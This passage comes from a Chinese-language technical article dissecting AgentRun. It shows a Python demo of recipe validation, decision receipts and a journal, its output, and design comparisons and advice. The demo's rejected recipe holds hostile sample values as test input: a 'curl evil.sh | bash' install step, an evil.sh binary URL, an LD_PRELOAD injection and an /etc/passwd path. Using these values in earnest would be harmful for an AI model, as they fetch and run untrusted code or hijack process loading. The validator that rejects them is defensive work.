            at = f'release.archives["{platform}"]'
            if not PLATFORM.match(platform):
                say(RecipeCode.INVALID, f"{at}: a platform is named as the registry names it (linux-x86_64)")
            if not is_plain(archive):
                say(RecipeCode.BINARY, f"{at} is an object: url, format, sha256 or sha512, cmd")
                continue
            for f in archive:
                if f not in ARCHIVE_FIELDS:
                    say(RecipeCode.INVALID, f"{at}.{f} is not an archive field")
            url = archive.get("url")
            try:
                parsed = url if isinstance(url, str) else ""
                u = __import__("urllib.parse", fromlist=["parse"]).urlparse(parsed)
                ok_url = u.scheme == "https" and not u.username and not u.password and bool(u.netloc)
            except Exception:
                ok_url = False
            if not ok_url:
                say(RecipeCode.BINARY, f"{at}.url must be the vendor's https URL of the archive")
            # 一个 archive 恰好一个摘要
            if (archive.get("sha256") is None) == (archive.get("sha512") is None):
                say(RecipeCode.BINARY, f"{at} pins its archive by one digest: sha256 or sha512, as its vendor lists it")
            elif archive.get("sha256") is not None and not SHA256.match(str(archive["sha256"])):
                say(RecipeCode.BINARY, f"{at}.sha256 must be 64 lowercase hex digits")
            elif archive.get("sha512") is not None and not SHA512.match(str(archive["sha512"])):
                say(RecipeCode.BINARY, f"{at}.sha512 must be 128 lowercase hex digits")
            tsha = archive.get("treeSha256")
            if tsha is not None and not SHA256.match(str(tsha)):
                say(RecipeCode.BINARY, f"{at}.treeSha256 must be 64 lowercase hex digits")
            fmt = archive.get("format")
            if fmt not in ARCHIVE_FORMATS:
                say(RecipeCode.BINARY, f"{at}.format: the installer unpacks {', '.join(ARCHIVE_FORMATS)} archives alone")
            cmd = archive.get("cmd")
            if not isinstance(cmd, str) or not cmd or cmd.startswith("/") or cmd.startswith("..") or ".." in cmd.split("/"):
                say(RecipeCode.PATHS, f"{at}.cmd is the binary's path inside the archive (./agent), never one outside it")

    # --- 规则 1: key 必须只属于这个 harness ---
    keys_field = recipe.get("keys")
    entries: list[tuple[str, str]] = []
    if not isinstance(keys_field, list):
        say(
            RecipeCode.KEYS,
            "keys is a list of the key names saved for this harness alone, "
            'each a name or { "name": its saved name, "env": the variable the agent reads it from }',
        )
    else:
        saved: set[str] = set()
        handed: set[str] = set()
        for item in keys_field:
            if isinstance(item, str):
                name, env = item, item
            elif is_plain(item):
                name, env = item.get("name", ""), item.get("env", item.get("name", ""))
            else:
                say(RecipeCode.KEYS, "keys holds a name or an object with a name and an env")
                continue
            if not isinstance(name, str) or not isinstance(env, str):
                say(RecipeCode.KEYS, "keys holds a name or an object with a name and an env")
                continue
            if name in saved:
                say(RecipeCode.KEYS, f"the key {name} is named twice: a saved key is handed under one name")
            saved.add(name)
            if not KEY_NAME.match(name):
                say(RecipeCode.KEYS, f"the key {name!r} is not a key's name (capitals, digits and _, at most 64)")
            elif server_owns(name):
                say(
                    RecipeCode.KEYS,
                    f"{name} is a key this server holds for something else; "
                    f"a recipe names only keys saved for its own harness",
                )
            elif not key_shaped(name):
                say(
                    RecipeCode.KEYS,
                    f"the key {name} is not named as a key: its name needs one of the segments "
                    f"{', '.join(SECRET_SEGMENTS)} ({name}_KEY, say), "
                    f"so no child of the server is ever handed it by its name",
                )
            if not KEY_NAME.match(env):
                say(RecipeCode.KEYS, f"the key {name}'s env {env!r} is not a key's name")
            elif server_owns(env) or env in SET_BY_ADAPTER:
                say(RecipeCode.ENV, f"the key {name} is handed as {env}, which the adapter, the proxy or the server sets")
            elif env in LAUNCH_ENV:
                say(RecipeCode.ENV, f"the key {name} is handed as {env}, which changes what the agent's process loads or runs")
            if env in handed:
                say(RecipeCode.KEYS, f"two keys are handed as {env}")
            handed.add(env)
            entries.append((name, env))

    # --- 规则 5: env 是白名单 ---
    env_field = recipe.get("env")
    key_names = {n for n, _ in entries} | {e for _, e in entries}
    if env_field is not None and not is_plain(env_field):
        say(RecipeCode.ENV, "env is an object of variable names and their literal values")
    elif is_plain(env_field):
        for name, value in env_field.items():
            if not ENV_NAME.match(name):
                say(RecipeCode.ENV, f"the env name {name!r} is not a variable name")
            elif server_owns(name) or key_shaped(name) or name in key_names:
                say(
                    RecipeCode.KEYS,
                    f"env names {name}, a key: a key is never written in a recipe; "
                    f"name it in keys, and only a key of this harness's own",
                )
            elif name in SET_BY_ADAPTER:
                say(RecipeCode.ENV, f"env names {name}, which the adapter or the proxy sets")
            elif name in LAUNCH_ENV:
                say(RecipeCode.ENV, f"env names {name}, which changes what the agent's process loads or runs")
            elif name not in AGENT_VARS["inherited"]:
                say(
                    RecipeCode.ENV,
                    f"env names {name}, which is not on the agent's allowlist "
                    f"({', '.join(sorted(AGENT_VARS['inherited']))})",
                )
            if not isinstance(value, str):
                say(RecipeCode.ENV, f"env's {name} is a literal string value")

    return problems


# ---------------------------------------------------------------------------
# 原语 2: Decision Receipt 重推导
# ---------------------------------------------------------------------------


@dataclass
class DecisionReceipt:
    """上游 DecisionReceipt 的最小子集。

    上游把 30+ 字段全记下来；本文只留复算需要的四个：rule / answers / questions / status。
    """

    status: str  # answered | failed | cancelled
    kind: str  # judge | pick | route | sift | ask
    rule: dict[str, Any] | None
    answers: dict[str, Any]
    questions: dict[str, Any]


def rederive_decision(receipt: DecisionReceipt) -> Any:
    """上游 rederiveDecision：凭据自己就能解释这个决策，不调模型。

    上游最重要的一条纪律在这里被保留：**不确定就返回 None，绝不 fail-open**。
    上游注释原话是 "never a fail-open {index: -1}"。
    """
    rule = receipt.rule
    if not rule or receipt.status != "answered":
        return None
    answers = receipt.answers

    if rule["kind"] == "judge":
        out = {}
        for qid, q in receipt.questions.items():
            a = answers.get(qid)
            if a is None:
                continue
            out[qid] = a.get("value")
        return out

    if rule["kind"] == "pick":
        a = answers.get("pick")
        if not isinstance(a, dict):
            return None
        choice = a.get("choice")
        if not isinstance(choice, str):
            return None
        none = rule.get("none") is not None and choice == rule["none"]
        if not none and choice not in rule.get("options", []):
            return None
        return {"index": None if none else rule["options"].index(choice), "none": none}

    if rule["kind"] == "route":
        a = answers.get("branch")
        if not isinstance(a, dict):
            return None
        if a.get("type") == "refusal":
            unsure = rule.get("unsure")
            return {"branch": None, "taken": unsure["branch"], "unsure": True, "refused": True} if unsure else None
        branch = a.get("choice")
        if not isinstance(branch, str):
            return None
        branches = rule.get("branches")
        if branches is not None and branch not in branches:
            return None
        unsure_rule = rule.get("unsure")
        if unsure_rule:
            conf = a.get("confidence")
            if not isinstance(conf, (int, float)) or conf != conf or conf in (float("inf"), float("-inf")):
                return None  # 缺少数值置信度不能当成"确定"，否则会 fail-open 走上选中的分支
            unsure = conf < unsure_rule["gte"]
            return {"branch": branch, "taken": unsure_rule["branch"] if unsure else branch, "unsure": unsure}
        return {"branch": branch, "taken": branch, "unsure": False}

    if rule["kind"] == "sift":
        kept: list[int] = []
        keep = rule.get("keep")
        for i in range(rule["items"]):
            if not keep:
                kept.append(i)
                continue
            a = answers.get("items", {}).get(str(i)) if isinstance(answers.get("items"), dict) else None
            if not isinstance(a, dict):
                continue
            value = a.get(keep["measure"])
            if not isinstance(value, (int, float)):
                continue
            if value >= keep["gte"]:
                kept.append(i)
        return {"kept": kept}

    if rule["kind"] == "ask":
        a = answers.get("ask")
        if not isinstance(a, dict):
            return None
        prob = a.get("probability")
        if not isinstance(prob, (int, float)):
            return None
        return {"holds": prob >= rule["gte"], "probability": prob}

    return None


# ---------------------------------------------------------------------------
# 原语 3: Canonical JSON + Journal 提交序列
# ---------------------------------------------------------------------------


def canonical_json(value: Any) -> str:
    """上游 canonicalJson：对象的键排序后序列化，与键的插入顺序无关。

    上游有两个不同口径的"规范 JSON"：canonicalJson（会调 toJSON、undefined 记作 null）
    和 canonical（不调 toJSON、undefined 记作字面量 undefined）。两者都持久化，
    所以不能互换。这个复刻用前者，并显式拒绝非有限数。
    """
    if value is None:
        return "null"
    if isinstance(value, bool):
        return "true" if value else "false"
    if isinstance(value, (int, float)):
        if isinstance(value, float) and (value != value or value in (float("inf"), float("-inf"))):
            raise ValueError("a journal holds finite JSON values only")
        return json.dumps(value)
    if isinstance(value, str):
        return json.dumps(value, ensure_ascii=False)
    if isinstance(value, (list, tuple)):
        return "[" + ",".join(canonical_json(v) for v in value) + "]"
    if isinstance(value, dict):
        return "{" + ",".join(f"{json.dumps(k, ensure_ascii=False)}:{canonical_json(value[k])}" for k in sorted(value)) + "}"
    raise TypeError(f"not JSON: {type(value).__name__}")


def canonical_hash(value: Any) -> str:
    """上游 canonicalHash：规范 JSON 的 SHA-256。"""
    return hashlib.sha256(canonical_json(value).encode("utf-8")).hexdigest()


@dataclass
class JournalRecord:
    """上游 JournalRecord 的骨架。

    上游的 record 由后端"整个保存、整个替换"，写入前有 generation 检查，
    写入时 revision 自增。binding 是这个 run 的身份：换了 workflow 或输入，
    就是另一个 run，不许接着跑。
    """

    binding: str
    inputs: dict[str, str]
    generation: int
    revision: int
    state: Any
    effects: list[dict[str, Any]] = field(default_factory=list)


class Journal:
    """上游 journal.ts 的最小复刻：单主、世代检查、整条替换、写入串行化。"""

    def __init__(self, backend: "Backend", binding: str, inputs: dict[str, str] | None = None):
        self.backend = backend
        self.binding = binding
        self.inputs = inputs or {}
        self.generation = 0
        self.revision = 0
        self.queue: list[Any] = []

    def open(self) -> "Journal":
        """上游 openJournal：拿到所有权，世代 +1。"""
        rec = self.backend.read()
        if rec is None:
            rec = JournalRecord(self.binding, dict(self.inputs), 0, 0, None)
        elif rec.binding != self.binding:
            raise ValueError(f"binding mismatch: this journal is bound to {rec.binding[:12]}, not {self.binding[:12]}")
        rec.generation += 1
        self.backend.write(rec)
        self.generation = rec.generation
        self.revision = rec.revision
        return self

    def commit(self, change) -> int:
        """上游 commit：读出来 -> 校验世代 -> 改 -> 世代自增 -> 整条写回。"""
        rec = self.backend.read()
        if rec is None or rec.generation != self.generation:
            raise RuntimeError("Run owner generation is not acquired")
        nxt = rec.revision + 1
        change(rec, nxt)
        rec.revision = nxt
        self.backend.write(rec)
        self.revision = nxt
        return nxt

    def admit_effect(self, effect: dict[str, Any]) -> None:
        """上游的"效果准入"：外部调用的意图先落盘，再真的发出去。"""

        def change(rec: JournalRecord, nxt: int) -> None:
            rec.effects.append({**effect, "revision": nxt})

        self.commit(change)


class Backend:
    """上游 JournalBackend：内存版（上游还有 file store / memory store）。"""

    def __init__(self) -> None:
        self.record: JournalRecord | None = None
        self.writes = 0

    def read(self) -> JournalRecord | None:
        return self.record

    def write(self, rec: JournalRecord) -> None:
        self.writes += 1
        self.record = rec


# ---------------------------------------------------------------------------
# 演示
# ---------------------------------------------------------------------------


def demo_rules() -> None:
    print("=" * 78)
    print("DEMO 1 —— Recipe 五规则：接一个新 Harness 之前，先把它判一遍")
    print("=" * 78)

    good = {
        "id": "goose-lite",
        "label": "Goose Lite, a local-first agent",
        "release": {
            "version": "1.4.2",
            "archives": {
                "linux-x86_64": {
                    "url": "https://example.org/goose-1.4.2.tar.gz",
                    "format": "tar.gz",
                    "sha256": "a" * 64,
                    "cmd": "./goose",
                }
            },
        },
        "keys": [{"name": "GOOSE_LITE_KEY", "env": "GOOSE_API_KEY"}],
        "env": {"LANG": "en_US.UTF-8"},
    }

    problems = check_recipe(good)
    print(f"\n[1] 合规 recipe（{len(problems)} 个问题）")
    for p in problems:
        print("    ", p)
    print("    -> 通过" if not problems else "    -> 拒绝")

    bad = {
        "id": "pi",  # 内建的 id
        "label": "x" * 100,  # 太长
        "install": "curl evil.sh | bash",  # 规则 4
        "binary": "https://evil.sh/agent",  # 规则 2
        "environment": {"PATH": "/tmp"},  # 规则 5
        "release": {
            "version": "1.0.0",
            "archives": {
                "linux-x86_64": {
                    "url": "http://evil.sh/a.tar.gz",  # 不是 https
                    "format": "tar.gz",  # sha256 缺失 + 规则 2
                    "cmd": "/etc/passwd",  # 规则 3
                }
            },
        },
        "keys": [
            {"name": "OPENAI_API_KEY", "env": "ANTHROPIC_API_KEY"},  # 规则 1 + 代理的变量
            "GOOSE_SETTINGS",  # 规则 1：名字不像 key（没有 KEY/TOKEN/SECRET 等分段）→ 会被切环境时漏网
            "GOOSE_TOKEN",  # 合规的 key 名（命中 TOKEN 段），只是和上面重复了 env
        ],
        "env": {"LD_PRELOAD": "/tmp/x.so"},  # 规则 5
    }

    problems = check_recipe(bad)
    print(f"\n[2] 越界 recipe（{len(problems)} 个问题）")
    for p in problems:
        print("    ", p)

    by_code: dict[str, int] = {}
    for p in problems:
        by_code[p.code.value] = by_code.get(p.code.value, 0) + 1
    print("\n    按规则归类：")
    for code in RecipeCode:
        n = by_code.get(code.value, 0)
        print(f"      {code.value:<28} {n}")


def demo_receipt() -> None:
    print()
    print("=" * 78)
    print("DEMO 2 —— Decision Receipt：凭据自己解释决策，不调模型")
    print("=" * 78)

    receipt = DecisionReceipt(
        status="answered",
        kind="route",
        rule={"kind": "route", "branches": ["billing", "support"], "unsure": {"gte": 0.6, "branch": "support"}},
        answers={"branch": {"choice": "billing", "confidence": 0.42}},
        questions={},
    )
    action = rederive_decision(receipt)
    print(f"\n[1] 置信度 0.42 < 阈值 0.6 -> 走 unsure 分支")
    print(f"    receipt.action = {action}")
    assert action == {"branch": "billing", "taken": "support", "unsure": True}, action

    receipt2 = DecisionReceipt(
        status="answered",
        kind="route",
        rule=receipt.rule,
        answers={"branch": {"choice": "billing", "confidence": 0.93}},
        questions={},
    )
    action2 = rederive_decision(receipt2)
    print(f"\n[2] 置信度 0.93 >= 阈值 0.6 -> 走选中的分支")
    print(f"    receipt.action = {action2}")
    assert action2 == {"branch": "billing", "taken": "billing", "unsure": False}, action2

    receipt3 = DecisionReceipt(
        status="answered",
        kind="route",
        rule=receipt.rule,
        answers={"branch": {"choice": "billing"}},  # 缺 confidence
        questions={},
    )
    action3 = rederive_decision(receipt3)
    print(f"\n[3] 缺 confidence -> 不 fail-open，返回 None")
    print(f"    receipt.action = {action3}")
    assert action3 is None, action3

    receipt4 = DecisionReceipt(
        status="answered",
        kind="route",
        rule=receipt.rule,
        answers={"branch": {"type": "refusal"}},
        questions={},
    )
    action4 = rederive_decision(receipt4)
    print(f"\n[4] 拒绝作答 + 有 unsure 分支 -> 走 unsure 分支")
    print(f"    receipt.action = {action4}")
    assert action4 == {"branch": None, "taken": "support", "unsure": True, "refused": True}, action4


def demo_journal() -> None:
    print()
    print("=" * 78)
    print("DEMO 3 —— Canonical Hash + Journal：durable 执行的最小骨架")
    print("=" * 78)

    wf = {"v": 2, "name": "triage", "root": {"node": "chain", "steps": [{"node": "extract", "label": "e"}]}}
    binding = canonical_hash(wf)
    print(f"\n[1] workflow 的 binding（canonical SHA-256）= {binding[:24]}...")
    wf2 = {"root": {"steps": [{"label": "e", "node": "extract"}], "node": "chain"}, "name": "triage", "v": 2}
    print(f"    键顺序打乱后的 binding           = {canonical_hash(wf2)[:24]}...")
    print(f"    两者相同？ {binding == canonical_hash(wf2)}")
    assert binding == canonical_hash(wf2)

    backend = Backend()
    j = Journal(backend, binding, {"input_sha": canonical_hash({"text": "hi"})}).open()
    print(f"\n[2] 打开 journal：generation={j.generation} revision={j.revision}")

    j.admit_effect({"id": "e1", "name": "search", "argsHash": canonical_hash({"q": "billing"})})
    print(f"    准入一个外部调用后：revision={j.revision} writes={backend.writes}")

    def mutate(rec: JournalRecord, nxt: int) -> None:
        rec.state = {"queue": "billing", "priority": "normal"}

    j.commit(mutate)
    print(f"    提交状态后：revision={j.revision} state={backend.record.state}")

    other = Journal(backend, "deadbeef" * 8)
    try:
        other.open()
        print("    ❌ 绑定不匹配竟然没报错")
    except ValueError as e:
        print(f"    换绑定再打开 -> 拒绝：{e}")

    print(f"\n[3] 整条替换的后端写次数 = {backend.writes}（每次 commit 一次，不做增量补丁）")


def main() -> None:
    print("agentrun_mvp —— 从 Parcha-ai/agentrun 抽离的三个核心机制\n")
    demo_rules()
    demo_receipt()
    demo_journal()
    print()
    print("=" * 78)
    print("全部通过：5 规则判定、凭据重推导、journal 提交序列")
    print("=" * 78)


if __name__ == "__main__":
    main()
````

### 5.1 实际运行输出

以下是 `python3 agentrun_mvp.py` 的真实输出（不是手写的）：

```text
agentrun_mvp —— 从 Parcha-ai/agentrun 抽离的三个核心机制

==============================================================================
DEMO 1 —— Recipe 五规则：接一个新 Harness 之前，先把它判一遍
==============================================================================

[1] 合规 recipe（0 个问题）
    -> 通过

[2] 越界 recipe（11 个问题）
     [RECIPE_INSTALLS_ITSELF] "install": a recipe runs no install step of its own; its owner installs its release with agentrun harness install --recipe
     [RECIPE_BINARY_UNPINNED] "binary": a recipe names no binary of its own; the binary is its release's archive, pinned by sha256
     [RECIPE_ENV_NOT_ALLOWLIST] "environment": the agent's environment is an allowlist; name each variable and its value in env
     [RECIPE_INVALID] id pi is a harness AgentRun already has, or a name its runs carry; give yours its own
     [RECIPE_INVALID] label is the harness's name in a sentence, 1 to 80 characters, none a control character
     [RECIPE_BINARY_UNPINNED] release.archives["linux-x86_64"].url must be the vendor's https URL of the archive
     [RECIPE_BINARY_UNPINNED] release.archives["linux-x86_64"] pins its archive by one digest: sha256 or sha512, as its vendor lists it
     [RECIPE_PATH_OUTSIDE] release.archives["linux-x86_64"].cmd is the binary's path inside the archive (./agent), never one outside it
     [RECIPE_ENV_NOT_ALLOWLIST] the key OPENAI_API_KEY is handed as ANTHROPIC_API_KEY, which the adapter, the proxy or the server sets
     [RECIPE_KEY_NOT_OWN] the key GOOSE_SETTINGS is not named as a key: its name needs one of the segments KEY, TOKEN, SECRET, PASSWORD, PASSWD, PASS, PAT, CREDENTIAL, CREDENTIALS, DSN (GOOSE_SETTINGS_KEY, say), so no child of the server is ever handed it by its name
     [RECIPE_ENV_NOT_ALLOWLIST] env names LD_PRELOAD, which changes what the agent's process loads or runs

    按规则归类：
      RECIPE_INVALID               2
      RECIPE_KEY_NOT_OWN           1
      RECIPE_BINARY_UNPINNED       3
      RECIPE_PATH_OUTSIDE          1
      RECIPE_INSTALLS_ITSELF       1
      RECIPE_ENV_NOT_ALLOWLIST     3

==============================================================================
DEMO 2 —— Decision Receipt：凭据自己解释决策，不调模型
==============================================================================

[1] 置信度 0.42 < 阈值 0.6 -> 走 unsure 分支
    receipt.action = {'branch': 'billing', 'taken': 'support', 'unsure': True}

[2] 置信度 0.93 >= 阈值 0.6 -> 走选中的分支
    receipt.action = {'branch': 'billing', 'taken': 'billing', 'unsure': False}

[3] 缺 confidence -> 不 fail-open，返回 None
    receipt.action = None

[4] 拒绝作答 + 有 unsure 分支 -> 走 unsure 分支
    receipt.action = {'branch': None, 'taken': 'support', 'unsure': True, 'refused': True}

==============================================================================
DEMO 3 —— Canonical Hash + Journal：durable 执行的最小骨架
==============================================================================

[1] workflow 的 binding（canonical SHA-256）= 96e1af98a72fe062fd4edf89...
    键顺序打乱后的 binding           = 96e1af98a72fe062fd4edf89...
    两者相同？ True

[2] 打开 journal：generation=1 revision=0
    准入一个外部调用后：revision=1 writes=2
    提交状态后：revision=2 state={'queue': 'billing', 'priority': 'normal'}
    换绑定再打开 -> 拒绝：binding mismatch: this journal is bound to 96e1af98a72f, not deadbeefdead

[3] 整条替换的后端写次数 = 3（每次 commit 一次，不做增量补丁）

==============================================================================
全部通过：5 规则判定、凭据重推导、journal 提交序列
==============================================================================
```

跑完你会看到两件事值得记住：

1. **11 个问题里有 4 个来自"字段白名单"这一步**——`install` / `binary` / `environment` 三个字段各自撞上一条规则，
   加上 id 撞内建 id。也就是说，**"recipe 不许干这些事"是靠字段名直接拒绝的**，不是靠逐个值的检查。
2. **`RECIPE_BINARY_UNPINNED` 一次占了 3 条**——URL 必须是 https、必须恰好一个摘要、格式必须在三种之内。
   **二进制不被 pin 住，是 AgentRun 拒绝一个 recipe 的最常见原因。**

---

## 六、横向对比：三个项目，三种"接 Harness"的路子

### 6.1 AgentRun vs ACP（Agent Client Protocol）vs 自建 Adapter

| 维度 | **AgentRun 的 Recipe + Module** | **ACP（协议）** | **传统自建 Adapter** |
|---|---|---|---|
| 抽象层 | 数据（JSON 配方）+ 小模块 | 协议（JSON-RPC 消息） | 代码（if/else 或类继承） |
| 加一个 Harness 的成本 | 写一个 JSON 文件 | 实现协议的客户端/服务端 | 写 N 行适配代码 |
| 谁能被接进来 | 只能说 ACP 的 Agent，或 recipe 能描述的 | 只能说实现 ACP 的 | 任何东西，但要写代码 |
| 加载期门禁 | 5 条规则 + 6 个错误码 | 无（协议层只管消息格式） | 无（靠代码作者自觉） |
| 能力差异表达 | `AdapterFacts` 声明式 | 协议方法存在与否 | 靠 `if (harness === ...)` |
| 崩溃恢复 | journal + 世代 + 绑定 | 协议不管 | 每个适配器自己搞 |
| 实测评分 | `harness-check` 三阶段 + 25 个 agent 评级 | 无 | 无 |

**设计差异的本质**：
ACP 说"**消息应该长什么样**"，AgentRun 额外说"**你凭什么被接进来**"。
协议保证互操作，但不管信任；AgentRun 的 recipe 层管的是信任。

### 6.2 AgentRun vs Cosmonapse（事件驱动、无 orchestrator loop）

Cosmonapse（562⭐ / Apache-2.0 / Python）是另一个把"多 Agent 系统"当作工程问题做的项目，
它的主张和 AgentRun 正好相反：

> Graph and loop frameworks ask you to declare control flow before you know what the system does... Cosmonapse takes the other side: concurrency, fan-out, retries and ordering are properties of the transport... rather than branches you drew in advance.

| 维度 | **AgentRun** | **Cosmonapse** |
|---|---|---|
| 核心主张 | 控制流是**显式声明**的（DSL + 验证器） | 控制流**不该提前声明**，并发是 transport 的属性 |
| 载体 | 类型化的 JSON workflow + JSON Schema | 类型化的 Signal + 一个 Envelope 格式 |
| 验证时机 | **加载期 + 干跑期**（不调模型跑一遍） | 运行时（观测平面 Prism 记录信号流） |
| 失败处理 | journal 世代 + 绑定，改了就换 run | transport 层的重试/顺序保证 |
| 底座 | 别人的 Harness（7 种） | 自己就是 runtime |
| 入口 | recipe / module | `pip install cosmonapse` + 画布设计器 |

**两个项目都在做"控制面"，但方向相反**：
AgentRun 认为"不可控的动态性是风险，要用验证器和规则把它压住"；
Cosmonapse 认为"提前声明的控制流是负担，应该把并发交给已经被验证了二十年的 transport"。

**我的判断**：AgentRun 的路子更适合"我要接管别人现成的 Agent"（底座不可控，必须加门禁）；
Cosmonapse 的路子更适合"我从零设计一个新系统"（底座可控，动态性是优点）。
**两者不冲突，甚至可以嵌套**——Cosmonapse 的 Signal 可以是 AgentRun run-adapter 的一种实现。

### 6.3 AgentRun vs 裸跑 Claude Code / Codex

最朴素的对照组：不用控制面，直接在 shell 里跑 `claude -p "..."` 或者 `codex exec "..."`。

| 维度 | **AgentRun 控制面** | **裸跑 CLI** |
|---|---|---|
| 崩溃后续跑 | journal + 世代 + 绑定，换了配置就是新 run | 重来（或者手动 `--resume`） |
| 成本可见性 | 每次请求记账，代理层强制 cap | 只能看 CLI 自己吐的日志 |
| 审批 | 控制台统一排队 | 每个 agent 各有一套 |
| 密钥隔离 | 白名单 env + 代理代持 | 你 shell 里有什么它就有什么 |
| 决策审计 | receipt 30+ 字段，凭据自证 | 除非 agent 自己写日志，否则什么都没有 |
| 接入新底座 | 一个 JSON 文件 | 已经跑着了，零成本 |
| 复杂度 | 需要部署一个 server | bash 就行 |

**这张表就是全文的结论**：**控制面不是"更省事"，是"出事之后你能说清楚"。**
裸跑在成功路径上永远更省事，但只要有一天你在凌晨两点问"昨天那个 run 到底看到什么、为什么这么选、花了多少钱"，
裸跑给不出答案，而 AgentRun 给得出 receipt。

---

## 七、优缺点：三个维度各说各的

### 7.1 架构简洁性 / 扩展性 / 易用性

| 维度 | 评价 | 具体依据 |
|---|---|---|
| **架构简洁性** | ⭐⭐⭐⭐☆ | "serve 读 facts，从不按 harness 名字分支"——这条纪律把 7 个 Harness 的差异压缩成 12 个数据字段。但 8,206 blobs 里 `packages/serve` 占 3,624 个，是全库最重的部分，**简化了扩展点，没简化实现总量** |
| **扩展性** | ⭐⭐⭐⭐⭐ | 本篇最强项。三层扩展路径：recipe（零代码）→ module（小包）→ 内建 adapter（完整控制）。`HARNESS.md` 62KB 是一份完整的第三方接入手册，读者能照着写自己的 module |
| **易用性** | ⭐⭐⭐☆☆ | `npx @parcha/agentrun` 就能起，但"起起来"和"用起来"是两回事：要理解 recipe 五条规则、要理解 binding 语义、要理解 facts 契约。**上手曲线陡，但每一个陡坡都有文档** |

### 7.2 性能 / 复杂度 / 维护性

| 维度 | 评价 | 具体依据 |
|---|---|---|
| **性能** | ⭐⭐⭐⭐☆ | 干跑（dry-run）在不调模型、不调 Jev、不调工具的前提下跑完整条工作流——这是省 token 的关键设计。合成值有预算上限（`SYNTHESIS_BUDGET`：100 万值 / 1600 万字符），防止 schema 写个 `minItems: 999999` 把内存吃光 |
| **复杂度** | ⭐⭐☆☆☆ | 259KB 的 `workflow.ts` + 84KB 的 `recovery/driver.ts` + 49KB 的 `harness-recipe.ts`。**这是"把物理世界的复杂度显式化"的必然代价**：你不想显式化，它就跑到别处去了（通常是在一次线上事故里） |
| **维护性** | ⭐⭐⭐⭐☆ | 上游的风格是"注释写设计意图而不是写代码在干什么"，这对维护者极友好——比如 `keyShaped` 那段解释"为什么是分段而不是后缀"，半年后接手的人不用重新推演。但 12 个 `harness-*.ts` 里必然有重复代码（每个 agent 的 quirks 各写一遍） |

**一句话总结**：
AgentRun 是**用工程复杂度换取运营确定性**的典型样本。
如果你只有一个 Harness、只需要跑通一次，这个交换是亏的；
如果你有 7 个 Harness、要管预算、要审计、要能接着跑，这个交换是赚的。

---

## 八、从零搭建启示

如果你要给自己的 Agent 栈做一层控制面，下面是最小可行实现清单。

### 8.1 必须做的五件事

| # | 做什么 | 最小实现 | AgentRun 的对应 |
|---|---|---|---|
| 1 | **接入期门禁** | 一个 JSON schema + 5~6 条规则，每条一个错误码，**判完再下载** | `harness-recipe.ts` 的 `RECIPE_CODES` |
| 2 | **能力声明** | 一份"事实"数据结构（wire / steer / resume / 内存占用 / 计费方式），**主控逻辑不许按名字分支** | `AdapterFacts` |
| 3 | **决策凭据** | 每次模型决策记一条：问了什么 / 答了什么 / 规则和阈值 / 动作 / 状态哈希 / 成本 | `decision-receipts.ts` |
| 4 | **崩溃续跑** | 一个 append-only 日志 + 世代号 + revision + 绑定哈希 | `recovery/journal.ts` |
| 5 | **不 fail-open** | 所有"不确定"路径返回显式的 None/Unknown，**不许用 `-1` / `false` / 空数组冒充** | `rederiveDecision` |

### 8.2 可以先省略的

- ❌ **DSL 与验证器**（`packages/dsl`，259KB）：如果你的流程是硬编码的，先用普通代码写
- ❌ **控制台 UI**（`apps/console`，867 文件）：先用 CLI 输出
- ❌ **沙箱矩阵**（`packages/computer`，748 文件）：先用 Docker
- ❌ **干跑器**：先用真实调用跑（但会花钱）
- ❌ **完整评分表**：先手写一个 Markdown 表

### 8.3 踩坑预警（每一条都是真会咬人的）

**⚠️ 坑 1：环境变量用黑名单 = 迟早漏。**
上游用的是**白名单**（`AGENT_VARS` 三个集合的并），只有 `PATH` / `LANG` / `TZ` 能从宿主继承。
如果你的系统里有一堆"我们自己塞进去的"变量（`HTTP_PROXY`、`AWS_REGION`、`OTEL_EXPORTER_...`），
白名单会让它们全部消失——**这是好事**，但你得逐个加回来。

**⚠️ 坑 2：密钥名的形状判定用 `includes` 会误伤。**
`key_shaped("MY_TOKEN_FILE")` 上游判为真（是密钥名），`key_shaped("TOKENIZER")` 判为假。
用 `if "TOKEN" in name` 的写法会把 `TOKENIZER` 也当成密钥——上游注释说这是 "the cheaper error"（多切一个无害的变量），
但反过来的错误（漏切）代价高得多。**判定规则要设计成"宁可多切"。**

**⚠️ 坑 3：`undefined < 0.6` 在 JS 里是 `false`。**
route 节点拿不到置信度时，`conf < gte` 不会抛错也不会报错，它就是"不小于"，于是"不确定"被当成"确定"。
AgentRun 显式挡了：

> A missing or non-numeric confidence must not compare false and re-derive as SURE (a fail-open onto the chosen branch).

**这个坑在 Python 里不存在**（`None < 0.6` 会 `TypeError`），但在 JS / TS 里天天踩。

**⚠️ 坑 4：一个 archive 只能有一个摘要。**
上游明确检查 `(archive.sha256 === undefined) === (archive.sha512 === undefined)`——两个都写或都不写都拒。
原因很实在：两个摘要同时存在时，**到底信哪个**就成了实现细节；只有一个，行为就确定了。

**⚠️ 坑 5：改了一半的 run 续跑下去，产出是"半旧半新"。**
AgentRun 的解法是 binding 覆盖 workflow 全文的哈希：

> A run resumes across a deploy, and is refused when one of these changed: changing any of them is a new run.

**你的实现里如果 binding 只覆盖"输入"不覆盖"流程"，这个 bug 一定会出现。**

**⚠️ 坑 6：先发出去再记账，崩溃后不知道发没发。**
AgentRun 的顺序是"**先准入（落盘意图）→ 再真的发**"。
这样崩溃后你能看到"有一次调用可能在路上"，去做对账，而不是盲目重试（重试 = 双倍扣费 + 副作用执行两次）。

### 8.4 一份 30 分钟能落地的起步清单

```
第 1 步（10 分钟）：定义 AgentFacts 数据结构，先只填 3 个字段
                    wire（模型协议）/ steer（能不能插话）/ resume（load 还是 restart）
                    → 写主控逻辑时，grep 一遍有没有出现 harness 名字的字面量

第 2 步（10 分钟）：写加载期门禁，6 个错误码，判完再下载
                    从"URL 必须 https + 必须有 sha256"开始——这两条能挡掉 80% 的问题

第 3 步（10 分钟）：给每次模型决策写一条 receipt
                    最小字段：questions / answers / rule+阈值 / action / state_sha256 / cost_usd
                    → 然后写 rederive，验证"凭据自己能解释决策"

第 4 步（后续）：加 journal。注意三个不变量：单主 / 世代检查 / 整条替换
```

---

## 九、趋势与判断

### 9.1 三个可观察的趋势

**趋势一：Harness 正在变成"被适配的资源"，而不是"被选用的框架"。**
Claude Code、Codex、OpenCode、pi、Goose、Cursor、Antigravity 各自有 CLI、有自己的配置目录、
有自己的工具协议。用户不会再因为"要换个 harness"而重写整个栈——他们会写一个 recipe。
**能同时管住多个 harness 的那层，才是有价值的层。**

**趋势二："零代码接入"必须配"加载期门禁"，否则就是零代码接管。**
